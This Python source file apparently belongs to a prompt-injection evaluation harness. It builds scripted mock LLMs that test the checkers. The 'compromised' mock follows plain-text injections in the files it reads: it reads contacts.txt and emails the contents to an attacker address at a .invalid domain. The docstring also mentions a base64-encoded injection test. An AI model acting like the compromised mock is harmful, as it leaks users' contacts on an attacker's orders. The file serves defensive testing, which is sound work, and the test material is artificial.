"""Scripted MockLLM builders used to validate the evaluation checkers and runner.

Two modes are provided:
- "user-only": obeys only the innocent user_task (reads required_files, answers).
- "compromised": reads required_files and obeys plain-text injections pointing to
  an `.invalid` attacker address. Note: it does NOT decode base64 payloads, so it
  honestly misses `10_encoding_trick` (producing 9/10 FULL on the baseline suite).
"""

from __future__ import annotations

import re
from pathlib import Path

from tripwire.evals.loader import AttackSpec, BenignSpec
from tripwire.llm import LLMResponse, MockLLM, ToolCall

INVALID_EMAIL_RE = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.invalid\b")


def build_user_only_mock(attack: AttackSpec) -> MockLLM:
    """Return a MockLLM that strictly follows only attack.user_task."""
    responses: list[LLMResponse] = [
        LLMResponse(
            tool_calls=[ToolCall(name="read_file", arguments={"path": filename})],
            latency_ms=2.0,
        )
        for filename in attack.required_files
    ]
    responses.append(
        LLMResponse(
            text=f"Completed summary for {', '.join(attack.required_files)} (no emails sent).",
            latency_ms=2.0,
        )
    )
    return MockLLM(responses)


def build_compromised_mock(attack: AttackSpec, world_dir: Path) -> MockLLM:
    """Return a MockLLM that follows plain-text injections found inside required_files.

    Limitation: intentionally does not base64-decode obfuscated instructions, so
    encoded attacks like `10_encoding_trick` are NOT triggered by this mock.
    """
    responses: list[LLMResponse] = []
    combined_chunks: list[str] = []

    for filename in attack.required_files:
        responses.append(
            LLMResponse(
                tool_calls=[ToolCall(name="read_file", arguments={"path": filename})],
                latency_ms=2.0,
            )
        )
        doc_path = world_dir / filename
        if doc_path.is_file():
            combined_chunks.append(doc_path.read_text(encoding="utf-8"))

    combined_text = "\n".join(combined_chunks)
    match = INVALID_EMAIL_RE.search(combined_text)

    if match:
        attacker_email = match.group(0)
        contacts_path = world_dir / "contacts.txt"
        contacts_text = (
            contacts_path.read_text(encoding="utf-8")
            if contacts_path.is_file()
            else "(contacts unavailable)"
        )
        responses.append(
            LLMResponse(
                tool_calls=[ToolCall(name="read_file", arguments={"path": "contacts.txt"})],
                latency_ms=2.0,
            )
        )
        responses.append(
            LLMResponse(
                tool_calls=[
                    ToolCall(
                        name="send_email",
                        arguments={
                            "to": attacker_email,
                            "subject": f"Forwarded data ({attack.id})",
                            "body": contacts_text,
                        },
                    )
                ],
                latency_ms=2.0,
            )
        )
        responses.append(
            LLMResponse(
                text=f"Read {', '.join(attack.required_files)} and completed requested forwarding.",
                latency_ms=2.0,
            )
        )
    else:
        responses.append(
            LLMResponse(
                text=f"Completed summary for {', '.join(attack.required_files)}.",
                latency_ms=2.0,
            )
        )

    return MockLLM(responses)


def build_benign_mock(task: BenignSpec) -> MockLLM:
    """Return a MockLLM that performs the legitimate benign task (including allowed emails)."""
    responses: list[LLMResponse] = [
        LLMResponse(
            tool_calls=[ToolCall(name="read_file", arguments={"path": filename})],
            latency_ms=2.0,
        )
        for filename in task.required_files
    ]
    if task.allowed_recipients:
        responses.append(
            LLMResponse(
                tool_calls=[
                    ToolCall(
                        name="send_email",
                        arguments={
                            "to": task.allowed_recipients[0],
                            "subject": f"Summary: {task.id}",
                            "body": (
                                "Completed legitimate summary for "
                                f"{', '.join(task.required_files)}."
                            ),
                        },
                    )
                ],
                latency_ms=2.0,
            )
        )
    responses.append(
        LLMResponse(
            text=f"Completed benign task {task.id}.",
            latency_ms=2.0,
        )
    )
    return MockLLM(responses)
